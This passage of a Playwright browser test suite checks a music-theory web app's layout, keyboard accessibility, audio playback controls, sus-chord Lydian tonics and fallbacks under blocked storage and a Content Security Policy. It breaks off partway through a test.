// Browser tests: the app served under its real security headers.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { chromium } from 'playwright';
import { startServer } from './serve.mjs';

let server;
let browser;
before(async () => { server = await startServer(); browser = await chromium.launch(); });
after(async () => { await browser?.close(); await server?.close(); });

async function open(path = '/', { init, initArg } = {}) {
  const page = await browser.newPage();
  page.setDefaultTimeout(5000);
  const problems = [];
  page.on('console', (m) => { if (/Content Security Policy|Refused to/.test(m.text())) problems.push(m.text()); });
  page.on('pageerror', (e) => problems.push(String(e)));
  if (init) await page.addInitScript(init, initArg);
  await page.goto(server.url + path);
  await page.waitForFunction(() => document.getElementById('tonic')?.textContent.length > 0, null, { timeout: 5000 });
  // Sound settings start folded away; most tests use the controls inside.
  await page.evaluate(() => { const d = document.getElementById('sound-settings'); if (d) d.open = true; });
  return { page, problems };
}

/** Waits until a "now playing" line says Playing (the piano loads on the first press). */
async function playing(page, sel = '#now-playing') {
  await page.waitForFunction((q) => /^Playing/.test(document.querySelector(q).textContent), sel);
}

async function enterChord(page, text) {
  await page.fill('#chord-text', text);
  await page.press('#chord-text', 'Enter');
}

// The Practice layout (docs/superpowers/specs/2026-12-14-practice-layout-design.md).
async function fresh(viewport) {
  const page = await browser.newPage(viewport ? { viewport } : undefined);
  page.setDefaultTimeout(5000);
  await page.goto(server.url + '/');
  await page.waitForFunction(() => document.getElementById('tonic')?.textContent.length > 0);
  return page;
}
const SOUND_IDS = ['direction', 'start-on', 'hold-tonic', 'drone-on', 'drone-other-field', 'drone-sound', 'loop-voicing', 'volume', 'stop-after', 'stop-after-hint'];

test('Practice reads chord, tonic, transport, keyboard, then the two halves', async () => {
  const page = await fresh();
  const order = await page.$$eval('#practice-root > *', (els) => els.map((e) => e.id || e.className));
  const at = (k) => order.findIndex((o) => o.includes(k));
  const seq = ['chord-card', 'result-card', 'transport', 'keyboard-section', 'halves'].map(at);
  assert.ok(seq.every((i) => i >= 0), order.join(' | '));
  assert.deepEqual([...seq].sort((a, b) => a - b), seq, order.join(' | '));
  const inside = await page.$$eval('#halves > section', (els) => els.map((e) => e.className));
  assert.ok(inside.findIndex((c) => c.includes('ladder-section')) < inside.findIndex((c) => c.includes('voicings-card')), inside.join(' | '));
  await page.close();
});

test('the transport row keeps the play buttons and tempo in view and folds the rest under Sound settings', async () => {
  const page = await fresh();
  assert.equal(await page.$eval('#sound-settings', (d) => d.open), false);
  for (const id of ['play-scale', 'chord-loop', 'drone', 'stop', 'bpm-number']) assert.ok(await page.isVisible('#' + id), id);
  for (const id of ['drone-sound', 'volume', 'stop-after']) assert.ok(!(await page.isVisible('#' + id)), id);
  for (const id of SOUND_IDS) assert.equal(await page.locator('#sound-settings #' + id).count(), 1, id);
  await page.close();
});

test('Sound settings open from the keyboard', async () => {
  const page = await fresh();
  await page.focus('#sound-settings summary');
  await page.keyboard.press('Enter');
  assert.equal(await page.$eval('#sound-settings', (d) => d.open), true);
  assert.ok(await page.isVisible('#drone-sound'));
  await page.keyboard.press('Tab');
  assert.ok(await page.evaluate(() => document.getElementById('sound-settings').contains(document.activeElement)));
  await page.close();
});

test('every Practice control id appears exactly once', async () => {
  const page = await fresh();
  for (const id of 'chord-root chord-quality chord-text play-scale direction start-on hold-tonic drone drone-on drone-other drone-sound loop-voicing chord-loop stop bpm-number bpm volume stop-after now-playing selected-scale ladder voicings keyboard'.split(' ')) {
    assert.equal(await page.evaluate((i) => document.querySelectorAll('#' + i).length, id), 1, id);
  }
  await page.close();
});

test('the chord row is even: the chord and tonic cards share a row at 1280 px', async () => {
  const page = await fresh({ width: 1280, height: 900 });
  const [c, r, t] = await page.$$eval('.chord-card, .result-card, #transport', (els) => els.map((e) => e.getBoundingClientRect().toJSON()));
  assert.ok(c && r && t, 'all three exist');
  assert.equal(Math.round(c.top), Math.round(r.top));
  assert.ok(t.top >= Math.max(c.bottom, r.bottom), `${t.top} vs ${c.bottom}, ${r.bottom}`);
  assert.ok(Math.abs(c.width - r.width) < 2 && Math.abs(r.right - t.right) < 2, 'the two cards split the row evenly, no empty gap');
  await page.close();
});

test('turning a tablet to portrait keeps the half that holds the focus', async () => {
  const page = await fresh({ width: 1180, height: 820 });
  await page.focus('#next-chord');
  await page.setViewportSize({ width: 820, height: 1180 });
  await page.waitForFunction(() => !document.getElementById('halves-tabs').hidden);
  assert.equal(await page.getAttribute('#tab-voicings', 'aria-selected'), 'true');
  assert.equal(await page.evaluate(() => document.activeElement.id), 'next-chord');
  await page.close();
});

test('Show notation is reachable from the Scales tab on a phone', async () => {
  const page = await fresh({ width: 390, height: 844 });
  assert.equal(await page.getAttribute('#tab-scales', 'aria-selected'), 'true');
  assert.equal(await page.isVisible('#show-notation'), true);
  await page.click('#show-notation');
  assert.ok(await page.locator('#ladder svg.staff-line-view').count() > 0, 'scale lines drawn');
  await page.close();
});

test('decorative arrows stay silent and draw as text, not emoji', async () => {
  const page = await fresh();
  assert.doesNotMatch(await page.locator('#sound-settings > summary').ariaSnapshot(), /▸/);
  const bad = await page.evaluate(() => {
    const out = [];
    const walk = document.createTreeWalker(document.getElementById('practice-root'), NodeFilter.SHOW_TEXT);
    for (let n = walk.nextNode(); n; n = walk.nextNode()) {
      const t = n.textContent;
      for (let i = t.indexOf('▶'); i >= 0; i = t.indexOf('▶', i + 1)) {
        const el = n.parentElement;
        if (t[i + 1] !== '︎') out.push(`no text style: ${el.id || el.className}`);
        if (!el.closest('[aria-hidden="true"], [aria-label]')) out.push(`read aloud: ${el.id || el.className}`);
      }
    }
    return out;
  });
  assert.deepEqual(bad, []);
  await page.close();
});

test('the Play card names the chosen scale without claiming it is playing', async () => {
  const page = await fresh();
  assert.match(await page.textContent('#now-playing'), /^Silent/);
  assert.doesNotMatch(await page.textContent('#transport .hint'), /^Playing/);
  assert.ok((await page.textContent('#transport .hint')).includes(await page.textContent('#selected-scale')));
  await page.close();
});

test('on a phone, Scales and Voicings are tabs, Scales first', async () => {
  const page = await fresh({ width: 390, height: 844 });
  assert.equal(await page.isVisible('#halves-tabs'), true);
  assert.equal(await page.getAttribute('#halves-tabs', 'role'), 'tablist');
  assert.equal(await page.getAttribute('#tab-scales', 'aria-selected'), 'true');
  assert.equal(await page.isVisible('.ladder-section'), true);
  assert.equal(await page.isVisible('.voicings-card'), false);
  await page.close();
});

test('tabs switch by click and by arrow keys', async () => {
  const page = await fresh({ width: 390, height: 844 });
  await page.click('#tab-voicings');
  assert.equal(await page.isVisible('.voicings-card'), true);
  assert.equal(await page.isVisible('.ladder-section'), false);
  await page.focus('#tab-voicings');
  await page.keyboard.press('ArrowLeft');
  assert.equal(await page.getAttribute('#tab-scales', 'aria-selected'), 'true');
  assert.equal(await page.evaluate(() => document.activeElement.id), 'tab-scales');
  await page.keyboard.press('End');
  assert.equal(await page.getAttribute('#tab-voicings', 'aria-selected'), 'true');
  assert.equal(await page.evaluate(() => document.activeElement.id), 'tab-voicings');
  await page.close();
});

test("switching tabs doesn't stop what is playing", async () => {
  const page = await fresh({ width: 390, height: 844 });
  await page.click('#drone');
  await playing(page);
  await page.click('#tab-voicings');
  assert.match(await page.textContent('#now-playing'), /^Playing/);
  await page.click('#stop');
  await page.close();
});

test('a new chord keeps the chosen tab', async () => {
  const page = await fresh({ width: 390, height: 844 });
  await page.click('#tab-voicings');
  await enterChord(page, 'G7');
  await page.waitForFunction(() => document.getElementById('tonic').textContent.includes('F')); // G7's Lydian tonic
  assert.equal(await page.getAttribute('#tab-voicings', 'aria-selected'), 'true');
  assert.equal(await page.isVisible('.voicings-card'), true);
  assert.ok(await page.locator('#voicings li').count() > 0);
  await page.close();
});

test('on a wide screen both halves show and there are no tab roles', async () => {
  const page = await fresh({ width: 1280, height: 800 });
  assert.equal(await page.isVisible('#halves-tabs'), false);
  assert.equal(await page.isVisible('.ladder-section'), true);
  assert.equal(await page.isVisible('.voicings-card'), true);
  const [a, b] = [await page.locator('.ladder-section').boundingBox(), await page.locator('.voicings-card').boundingBox()];
  assert.ok(Math.abs(a.y - b.y) < 2 && b.x > a.x, 'side by side');
  assert.equal(await page.locator('#halves [role="tabpanel"], #halves [role="tab"]').count(), 0);
  await page.close();
  const phone = await fresh({ width: 390, height: 844 });
  await phone.click('#tab-voicings');
  await phone.setViewportSize({ width: 1280, height: 800 });
  await phone.waitForFunction(() => document.getElementById('halves-tabs').hidden);
  assert.equal(await phone.isVisible('.ladder-section'), true);
  assert.equal(await phone.isVisible('.voicings-card'), true);
  assert.equal(await phone.locator('#halves [role="tab"], #halves [role="tabpanel"], #halves [tabindex]').count(), 0);
  await phone.close();
});

test('the app carries its maker’s name: in the header, the footer and the page metadata', async () => {
  const { page, problems } = await open();
  const by = page.locator('.app-header .brand-by a');
  assert.equal(await by.textContent(), 'David Petry');
  assert.equal(await by.getAttribute('href'), 'https://david-petry-site.davidpetry.workers.dev/');
  assert.doesNotMatch(await page.content(), /david-petry\.netlify\.app/, 'no link to the old address');
  assert.equal(await page.getAttribute('meta[name="author"]', 'content'), 'David Petry');
  assert.match(await page.textContent('.app-footer'), /Made by David Petry/);
  assert.equal(await page.getAttribute('.app-footer a[href*="LICENSE"]', 'href'), 'https://github.com/davidpetry-cloud/Lydian-Chromatic-Explorer-/blob/main/LICENSE');
  assert.deepEqual(problems, []);
  await page.close();
});

test('the footer invites people to collaborate on GitHub: one link, a new tab, said aloud, a 44 px target, fits a phone', async () => {
  for (const [width, theme] of [[1280, 'dark'], [390, 'light'], [320, 'dark']]) {
    const phone = await browser.newPage({ viewport: { width, height: 800 } });
    await phone.addInitScript((t) => { try { localStorage.setItem('lce.theme', JSON.stringify(t)); } catch {} }, theme);
    await phone.goto(server.url + '/');
    const link = phone.locator('.app-footer a[href="https://github.com/davidpetry-cloud/Lydian-Chromatic-Explorer-"]');
    assert.equal(await link.count(), 1, `${width}px`);
    assert.equal(await link.getAttribute('target'), '_blank');
    assert.match(await link.getAttribute('rel'), /noopener/);
    assert.match(await link.textContent(), /Collaborate on GitHub/);
    const name = await link.evaluate((el) => el.getAttribute('aria-labelledby').split(' ').map((i) => document.getElementById(i).textContent).join(' '));
    assert.match(name, /Collaborate on GitHub opens in a new tab$/);
    assert.ok((await link.boundingBox()).height >= 44, `${width}px: link is under 44 px tall`);
    assert.equal(await phone.evaluate(() => document.documentElement.scrollWidth), width, `${width}px sideways scroll`);
    await phone.close();
  }
});

const loopNow = (page) => page.evaluate(async () => {
  const c = (await import('/js/main.js')).app.transport.current();
  return c && { kind: c.kind, notes: c.steps[0], label: c.label };
});

test('Chord loop plays the picked voicing (Close by default) and remembers the pick', async () => {
  const { page, problems } = await open();
  await page.selectOption('#stop-after', '0'); // until Stop: a slow machine mustn't reach the 2-bar fade mid-test
  assert.equal(await page.inputValue('#loop-voicing'), 'close');
  assert.equal(await page.$eval('#loop-voicing', (s) => s.selectedOptions[0].textContent), 'Close (default)');
  await page.click('#chord-loop');
  await playing(page);
  let p = await loopNow(page);
  assert.deepEqual(p.notes, [36, 59, 60, 64, 67], 'the bass, then the Close voicing');
  assert.match(p.label, /CΔ7 chord loop, Close, \d+ bpm/);
  await page.selectOption('#loop-voicing', 'drop2');
  await page.waitForFunction(() => /Drop 2/.test(document.getElementById('now-playing').textContent));
  p = await loopNow(page);
  const drop2 = await page.evaluate(async () => {
    const { voiceAs } = await import('/js/theory/voicings.js');
    const { parseChord } = await import('/js/theory/chords.js');
    return voiceAs('drop2', parseChord('Cmaj7'));
  });
  assert.deepEqual(p.notes, [36, ...drop2]);
  await page.$eval('#bpm', (el) => { el.value = '123'; el.dispatchEvent(new Event('input')); });
  assert.match(await page.textContent('#now-playing'), /Drop 2, 123 bpm/, 'a tempo change keeps the voicing in the label');
  await page.click('#stop');
  await page.reload();
  assert.equal(await page.inputValue('#loop-voicing'), 'drop2', 'remembered');
  assert.deepEqual(problems, []);
  await page.close();
});

test('a sus chord’s loop follows Hear from (Quartal from F, then from B♭)', async () => {
  const { page, problems } = await open();
  await page.selectOption('#stop-after', '0'); // until Stop: a slow machine mustn't reach the 2-bar fade mid-test
  await page.selectOption('#loop-voicing', 'quartal');
  await enterChord(page, 'Csus4');
  await page.waitForFunction(() => !document.getElementById('sus-panel').hidden);
  await page.click('#chord-loop');
  await playing(page);
  const fromF = (await loopNow(page)).notes.slice(1);
  await page.locator('#sus-tonics button', { hasText: 'B♭' }).click();
  await page.waitForFunction(() => /B♭ Lydian/.test(document.getElementById('parent-name').textContent));
  await page.waitForTimeout(200);
  const fromBb = (await loopNow(page)).notes.slice(1);
  const expected = await page.evaluate(async () => {
    const { voiceAs } = await import('/js/theory/voicings.js');
    const { parseChord } = await import('/js/theory/chords.js');
    const { parseNote } = await import('/js/theory/notes.js');
    return voiceAs('quartal', parseChord('Csus4'), { centre: parseNote('Bb') });
  });
  assert.deepEqual(fromBb, expected);
  assert.notDeepEqual(fromBb, fromF, 'the parent heard changes the voicing');
  await page.click('#stop');
  assert.deepEqual(problems, []);
  await page.close();
});

test('a loop voicing that does not fit the chord plays Close and says so', async () => {
  const { page, problems } = await open();
  await page.selectOption('#loop-voicing', 'rootlessA');
  await enterChord(page, 'Csus4');
  await page.waitForFunction(() => /Rootless A \(not for Csus4\)/.test(document.getElementById('loop-voicing').textContent));
  await page.click('#chord-loop');
  await playing(page);
  const p = await loopNow(page);
  assert.match(p.label, /Csus4 chord loop, Close \(Rootless A doesn’t fit Csus4\)/);
  const close = await page.evaluate(async () => {
    const { voiceAs } = await import('/js/theory/voicings.js');
    const { parseChord } = await import('/js/theory/chords.js');
    return voiceAs('close', parseChord('Csus4'));
  });
  assert.deepEqual(p.notes.slice(1), close);
  await page.click('#stop');
  assert.deepEqual(problems, []);
  await page.close();
});

test('the held drone is off by default, and ticking it is remembered', async () => {
  const { page } = await open();
  assert.equal(await page.isChecked('#hold-tonic'), false);
  await page.click('#play-scale');
  await playing(page);
  assert.equal(await page.evaluate(async () => (await import('/js/main.js')).app.transport.current().drone), null, 'a scale alone, no drone');
  await page.click('#stop');
  await page.check('#hold-tonic');
  await page.reload();
  assert.equal(await page.isChecked('#hold-tonic'), true);
  await page.close();
});

test('while sound plays, a Stop bar is pinned on every view, and Esc stops everything', async () => {
  const { page, problems } = await open();
  assert.equal(await page.isHidden('#stop-bar'), true);
  await page.selectOption('#stop-after', '0'); // a slow machine mustn't reach the 2-bar fade mid-test
  await page.click('#chord-loop');
  await playing(page);
  assert.equal(await page.isVisible('#stop-bar'), true);
  assert.equal((await page.textContent('#stop-bar-text')).replace(/\s+/g, ' ').trim(), 'Sound is playing. Esc also stops.');
  await page.click('#tab-gravity');
  await page.waitForFunction(() => document.activeElement?.id === 'h-gravity'); // the tab switch has finished moving focus
  assert.equal(await page.isVisible('#stop-bar'), true, 'on every view');
  await page.focus('#stop-bar-stop');
  await page.keyboard.press('Enter');
  await page.waitForFunction(async () => !(await import('/js/main.js')).app.transport.isPlaying());
  assert.equal(await page.isHidden('#stop-bar'), true);
  assert.equal(await page.evaluate(() => document.activeElement?.id), 'main', 'focus lands in the page, not lost');
  await page.click('#tab-practice');
  await page.click('#drone');
  await playing(page);
  await page.keyboard.press('Escape');
  await page.waitForFunction(async () => !(await import('/js/main.js')).app.transport.isPlaying());
  assert.equal(await page.getAttribute('#stop', 'aria-keyshortcuts'), 'Escape');
  assert.deepEqual(problems, []);
  await page.close();
});

test('the Stop bar fits a 320 px screen and covers nothing', async () => {
  const page = await browser.newPage({ viewport: { width: 320, height: 640 } });
  await page.goto(server.url + '/');
  await page.waitForFunction(() => document.querySelectorAll('#voicings li').length > 0);
  await page.click('#sound-settings > summary'); // Stop after lives under Sound settings
  await page.selectOption('#stop-after', '0'); // keep playing through the whole tab-through
  await page.click('#chord-loop');
  await page.waitForFunction(() => !document.getElementById('stop-bar').hidden);
  assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= 320), 'no sideways scroll');
  const gap = await page.evaluate(() => parseFloat(getComputedStyle(document.body).paddingBottom) >= document.getElementById('stop-bar').getBoundingClientRect().height);
  assert.ok(gap, 'the page leaves room for the bar');
  assert.ok(await page.evaluate(() => { const t = document.getElementById('stop-bar-text'); return t.scrollWidth <= t.clientWidth; }), 'the bar shows all its words');
  // Tabbing through the page, no focused control is hidden behind the bar (WCAG 2.4.11).
  const hidden = [];
  for (let i = 0; i < 60; i++) {
    await page.keyboard.press('Tab');
    const r = await page.evaluate(() => {
      const el = document.activeElement;
      const bar = document.getElementById('stop-bar');
      if (!el || el === document.body || bar.contains(el) || bar.hidden) return null; // past the last control, focus leaves the page
      const a = el.getBoundingClientRect(), b = bar.getBoundingClientRect();
      return a.bottom > b.top + 1 && a.height > 0 ? `${el.id || el.textContent.trim().slice(0, 20)} [${Math.round(a.top)}–${Math.round(a.bottom)} vs bar ${Math.round(b.top)}, y ${Math.round(scrollY)}]` : null;
    });
    if (r) hidden.push(r);
  }
  assert.deepEqual(hidden, [], 'no focused control sits under the bar');
  await page.click('#stop-bar-stop');
  await page.close();
});

test('a held organ drone fades in over a second (real audio graph)', async () => {
  const { page } = await open();
  const r = await page.evaluate(async () => {
    const { createEngine } = await import('/js/audio/engine.js');
    class Offline extends OfflineAudioContext { constructor() { super(1, 44100 * 2, 44100); } get state() { return 'running'; } }
    const e = createEngine({ AudioContextCtor: Offline, volume: 0.7 });
    await e.resume();
    e.hold([48, 55], 0, { gain: 0.12, instrument: 'organ', fadeIn: 1 });
    const x = (await e.context().startRendering()).getChannelData(0);
    const rms = (a, b) => { const w = x.subarray(a * 44100, b * 44100); return Math.sqrt(w.reduce((s, v) => s + v * v, 0) / w.length); };
    return { start: rms(0, 0.1), full: rms(1.2, 1.6) };
  });
  assert.ok(r.start < r.full / 5, `quiet at first, full after a second: ${JSON.stringify(r)}`);
  await page.close();
});

test('tempo: 88 by default, typed or slid, kept in range', async () => {
  const { page, problems } = await open();
  await page.selectOption('#stop-after', '0'); // until Stop: a slow machine mustn't reach the 2-bar fade mid-test
  assert.equal(await page.inputValue('#bpm'), '88');
  assert.equal(await page.inputValue('#bpm-number'), '88');
  await page.click('#chord-loop');
  await playing(page);
  assert.match(await page.textContent('#now-playing'), /88 bpm/);
  await page.fill('#bpm-number', '132');
  await page.press('#bpm-number', 'Enter');
  assert.equal(await page.inputValue('#bpm'), '132', 'the slider follows the typed tempo');
  assert.match(await page.textContent('#now-playing'), /132 bpm/);
  await page.fill('#bpm-number', '500');
  await page.press('#bpm-number', 'Enter');
  assert.equal(await page.inputValue('#bpm-number'), '200', 'kept in range');
  await page.fill('#bpm-number', '');
  await page.press('#bpm-number', 'Tab');
  assert.equal(await page.inputValue('#bpm-number'), '200', 'an empty box goes back to the tempo');
  await page.$eval('#bpm', (el) => { el.value = '60'; el.dispatchEvent(new Event('input')); });
  assert.equal(await page.inputValue('#bpm-number'), '60', 'the box follows the slider');
  await page.click('#stop');
  assert.deepEqual(problems, []);
  await page.close();
});

test('the app loads cleanly under the CSP', async () => {
  const { page, problems } = await open();
  assert.deepEqual(problems, []);
  assert.equal(await page.isVisible('#view-practice'), true);
  await page.close();
});

test('typing Dm7 shows F Lydian', async () => {
  const { page } = await open();
  await enterChord(page, 'Dm7');
  assert.match(await page.textContent('#tonic'), /F/);
  assert.equal((await page.textContent('#parent-notes')).trim(), 'F G A B C D E');
  await page.close();
});

test('a bad chord shows a message and keeps the last good one', async () => {
  const { page } = await open();
  await enterChord(page, 'Dm7');
  await enterChord(page, 'H7');
  assert.match(await page.textContent('#chord-error'), /“H”/);
  assert.match(await page.textContent('#tonic'), /F/);
  await page.close();
});

test('flat chords stay flat', async () => {
  const { page } = await open();
  await enterChord(page, 'Gb7');
  assert.match(await page.textContent('#tonic'), /F♭/);
  await page.close();
});

test('the app works when storage is blocked', async () => {
  const { page, problems } = await open('/', {
    init: () => { Object.defineProperty(window, 'localStorage', { get() { throw new Error('blocked'); } }); },
  });
  assert.deepEqual(problems, []);
  assert.equal(await page.inputValue('#chord-text'), 'Cmaj7');
  assert.match(await page.textContent('#tonic'), /^\s*C\s*$/);
  await page.close();
});

test('Show notation works when storage is blocked', async () => {
  const { page, problems } = await open('/', {
    init: () => { Object.defineProperty(window, 'localStorage', { get() { throw new Error('blocked'); } }); },
  });
  await page.click('#show-notation');
  assert.equal(await page.getAttribute('#show-notation', 'aria-pressed'), 'true');
  assert.ok(await page.locator('#voicings svg.staff').count() > 0, 'staves drawn without storage');
  await page.click('#show-notation');
  assert.equal(await page.locator('#voicings svg.staff').count(), 0, 'and hidden again');
  assert.deepEqual(problems, []);
  await page.close();
});

test('a corrupt saved chord falls back to Cmaj7', async () => {
  const { page } = await open('/', { init: () => { try { localStorage.setItem('lce.chord', '"zzz"'); } catch {} } });
  assert.equal(await page.inputValue('#chord-text'), 'Cmaj7');
  await page.close();
});

test('pressing Play twice then Stop leaves silence', async () => {
  const { page } = await open();
  await page.click('#play-scale');
  await page.click('#play-scale');
  await page.click('#stop');
  await page.waitForFunction(() => document.getElementById('live').textContent === 'Stopped');
  assert.equal(await page.getAttribute('#play-scale', 'aria-pressed'), 'false');
  await page.close();
});

test('Esc while the piano loads cancels the press', async () => {
  const { page } = await open();
  const held = [];
  await page.route('**/audio/piano/**', (route) => { held.push(route); });
  await page.click('#chord-loop');
  await page.waitForFunction(() => document.getElementById('now-playing').textContent === 'Loading the piano…');
  await page.keyboard.press('Escape');
  for (let i = 0; i < 50 && held.length < 25; i++) await page.waitForTimeout(50);
  for (const r of held) await r.continue();
  await page.waitForTimeout(1500);
  assert.equal(await page.evaluate(async () => (await import('/js/main.js')).app.transport.isPlaying()), false, 'nothing starts after Esc');
  await page.close();
});

test('Esc in a search box with text clears the search first, and stops on the next press', async () => {
  const { page } = await open();
  await page.selectOption('#stop-after', '0'); // until Stop: a slow machine mustn't reach the 2-bar fade mid-test
  await page.click('#chord-loop');
  await playing(page);
  await page.click('#tab-reference');
  await page.fill('#ref-search', 'sus');
  await page.press('#ref-search', 'Escape');
  assert.equal(await page.evaluate(async () => (await import('/js/main.js')).app.transport.isPlaying()), true);
  await page.press('#ref-search', 'Escape');
  await page.waitForFunction(async () => !(await import('/js/main.js')).app.transport.isPlaying());
  await page.close();
});

test('Learn’s Stop buttons say Esc also stops', async () => {
  const { page } = await open('/#learn');
  const stops = page.locator('.learn-stop');
  assert.ok(await stops.count() > 0);
  assert.equal(await stops.first().getAttribute('aria-keyshortcuts'), 'Escape');
  await page.close();
});

test('Stop pressed while the piano loads keeps it silent (scale and keyboard key)', async () => {
  const { page } = await open();
  // Hold the recordings back until after Stop, so Stop really lands mid-load.
  const held = [];
  await page.route('**/audio/piano/**', (route) => { held.push(route); });
  await page.click('#play-scale');
  await page.locator('#keyboard [role="button"][tabindex="0"]').press('Enter');
  await page.waitForFunction(() => document.getElementById('now-playing').textContent === 'Loading the piano…');
  await page.click('#stop');
  for (let i = 0; i < 50 && held.length < 25; i++) await page.waitForTimeout(50);
  assert.equal(held.length, 25, 'every recording was held back until after Stop');
  for (const r of held) await r.continue();
  await page.waitForTimeout(1500);
  const state = await page.evaluate(async () => {
    const { app } = await import('/js/main.js');
    return { playing: app.transport.isPlaying(), sound: app.engine.sound() };
  });
  assert.deepEqual(state, { playing: false, sound: 'piano' });
  assert.equal(await page.getAttribute('#play-scale', 'aria-pressed'), 'false');
  assert.doesNotMatch(await page.textContent('#now-playing'), /Playing|Loading/);
  await page.close();
});

test('the keyboard can be reached and walked with arrow keys', async () => {
  const { page } = await open();
  await page.focus('#chord-text');
  assert.equal(await page.evaluate(() => document.activeElement.id), 'chord-text');
  await page.locator('#keyboard [role="button"][tabindex="0"]').focus();
  const first = await page.evaluate(() => document.activeElement.getAttribute('aria-label'));
  await page.keyboard.press('ArrowRight');
  const second = await page.evaluate(() => document.activeElement.getAttribute('aria-label'));
  assert.notEqual(first, second);
  assert.match(second, /^[A-G]/);
  await page.close();
});

test('the gravity circle shows twelve tones in order from the tonic', async () => {
  const { page, problems } = await open('/#gravity');
  assert.equal(await page.isVisible('#view-gravity'), true);
  assert.equal(await page.locator('#gravity-circle .gnode').count(), 12);
  const first = await page.locator('#gravity-circle .gnode[data-rank="1"]').getAttribute('aria-label');
  assert.match(first, /^C\b/);
  assert.equal(await page.locator('#gravity-table tbody tr').count(), 12);
  assert.deepEqual(problems, []);
  await page.close();
});

test('arrow keys walk the gravity order and Enter explains a tone', async () => {
  const { page } = await open('/#gravity');
  await page.locator('#gravity-circle .gnode[tabindex="0"]').focus();
  await page.keyboard.press('ArrowRight');
  await page.keyboard.press('Enter');
  assert.match(await page.textContent('#gravity-note'), /rank 2 of 12/);
  await page.close();
});

test('the gravity tonic follows the Practice chord', async () => {
  const { page } = await open();
  await enterChord(page, 'Dm7');
  await page.click('#tab-gravity');
  const first = await page.locator('#gravity-circle .gnode[data-rank="1"]').getAttribute('aria-label');
  assert.match(first, /^F\b/);
  await page.close();
});

test('reference search filters the glossary as you type', async () => {
  const { page, problems } = await open('/#reference');
  const total = await page.locator('#glossary .gloss').count();
  assert.ok(total >= 15);
  await page.fill('#ref-search', 'gravity');
  const visible = page.locator('#glossary .gloss:visible');
  const count = await visible.count();
  assert.ok(count >= 1 && count < total);
  for (const text of await visible.allTextContents()) assert.match(text, /gravity/i);
  assert.match(await page.textContent('#ref-count'), /\d+/);
  await page.fill('#ref-search', '');
  assert.equal(await page.locator('#glossary .gloss:visible').count(), total);
  assert.deepEqual(problems, []);
  await page.close();
});

test('a sus chord is heard from the drone note when it is one of its Lydian tonics', async () => {
  const { page } = await open();
  await enterChord(page, 'Csus4');
  await page.waitForFunction(() => /F Lydian/.test(document.getElementById('parent-name').textContent));
  await page.selectOption('#drone-on', 'other');
  await page.selectOption('#drone-other', 'Bb');
  await page.waitForFunction(() => /B♭ Lydian/.test(document.getElementById('parent-name').textContent));
  assert.match(await page.textContent('#voicings-heard'), /B♭/);
  await page.selectOption('#drone-other', 'G');
  await page.waitForFunction(() => /^F Lydian/.test(document.getElementById('parent-name').textContent));
  await page.close();
});

test('a sus chord shows its Lydian tonics, and Hear from sets the drone (and keeps it)', async () => {
  const { page, problems } = await open();
  assert.equal(await page.isHidden('#sus-panel'), true, 'no panel for Cmaj7');
  await enterChord(page, 'Csus4');
  await page.waitForFunction(() => !document.getElementById('sus-panel').hidden);
  assert.match(await page.textContent('#sus-readings'), /no single parent scale.*Also read as: Fsus2 · G7sus4 \(no 5th\)/s);
  const buttons = page.locator('#sus-tonics button');
  assert.deepEqual(await buttons.allTextContents(), ['Hear from F', 'Hear from B♭', 'Hear from E♭', 'Hear from A♭', 'Hear from D♭']);
  assert.equal(await buttons.nth(0).getAttribute('aria-pressed'), 'true');
  assert.match(await page.textContent('#sus-ladder'), /D♭ major pentatonic/);
  await buttons.nth(1).click();
  await page.waitForFunction(() => /B♭ Lydian/.test(document.getElementById('parent-name').textContent));
  assert.equal(await page.inputValue('#drone-on'), 'other');
  assert.equal(await page.inputValue('#drone-other'), 'Bb');
  assert.equal(await page.locator('#sus-tonics button').nth(1).getAttribute('aria-pressed'), 'true');
  assert.match(await page.evaluate(() => localStorage.getItem('lce.drone')), /"note":"Bb"/);
  await enterChord(page, 'Cmaj7');
  await page.waitForFunction(() => document.getElementById('sus-panel').hidden);
  assert.equal(await page.inputValue('#drone-other'), 'Bb', 'Hear from is a lasting drone setting (David)');
  assert.deepEqual(problems, []);
  await page.close();
});

test('a sus chord on a double-sharp root renders, and survives a reload', async () => {
  const { page, problems } = await open();
  await enterChord(page, 'Exsus4');
  await page.waitForFunction(() => !document.getElementById('sus-panel').hidden);
  await page.reload();
  await page.waitForFunction(() => /E𝄪sus4/.test(document.getElementById('chord-name').textContent));
  assert.deepEqual(problems, []);
  await page.close();
});

test('a playing lead into a sus chord follows a drone change even without the held drone', async () => {
  const { page } = await open();
  await page.selectOption('#stop-after', '0'); // until Stop: a slow machine mustn't reach the 2-bar fade mid-test
  await page.uncheck('#hold-tonic');
  await page.selectOption('#lead-from', 'quartal');
  await nextChord(page, 'Csus4');
  await lead(page, 'Smooth').locator('button').click();
  await playing(page);
  const target = () => page.evaluate(async () => (await import('/js/main.js')).app.transport.current()?.steps[1].slice(1));
  assert.ok((await target()).includes(59), 'heard from F Lydian first: B natural');
  await page.selectOption('#drone-on', 'other');
  await page.selectOption('#drone-other', 'Bb');
  await page.waitForTimeout(300);
  const now = await target();
  assert.ok(now.includes(58) && !now.includes(59), `the sound follows the screen (B♭ Lydian): ${now}`);
  await page.click('#stop');
  await page.close();
});

test('Hear from is announced even while another view is playing', async () => {
  const { page } = await open();
  await page.selectOption('#stop-after', '0'); // until Stop: a slow machine mustn't reach the 2-bar fade mid-test
  await enterChord(page, 'Csus4');
  await page.evaluate(async () => {
    const { app } = await import('/js/main.js');
    await app.engine.resume();
    app.transport.play({ kind: 'drone', owner: 'gravity', steps: [[60]], durations: [4], loop: true, bpm: 80, label: 'Gravity test' });
  });
  await page.locator('#sus-tonics button', { hasText: 'B♭' }).click();
  await page.waitForFunction(() => /C sus 4: Lydian tonic B flat/.test(document.getElementById('live').textContent), null, { timeout: 3000 });
  await page.evaluate(async () => (await import('/js/main.js')).app.transport.stop('user'));
  await page.close();
});

test('Clyd7 shows its two homes, and Hear from F♯ switches to F♯ Lydian', async () => {
  const { page, problems } = await open();
  await enterChord(page, 'Clyd7');
  await page.waitForFunction(() => !document.getElementById('sus-panel').hidden);
  assert.match(await page.textContent('#sus-readings'), /Clyd7 \(C F♯ B♭\) has two homes/);
  const buttons = page.locator('#sus-tonics button');
  assert.deepEqual(await buttons.allTextContents(), ['Hear from C (Lydian Flat Seventh)', 'Hear from F♯ (Lydian)']);
  assert.match(await page.textContent('#parent-name'), /^C Lydian Flat Seventh/);
  await buttons.nth(1).click();
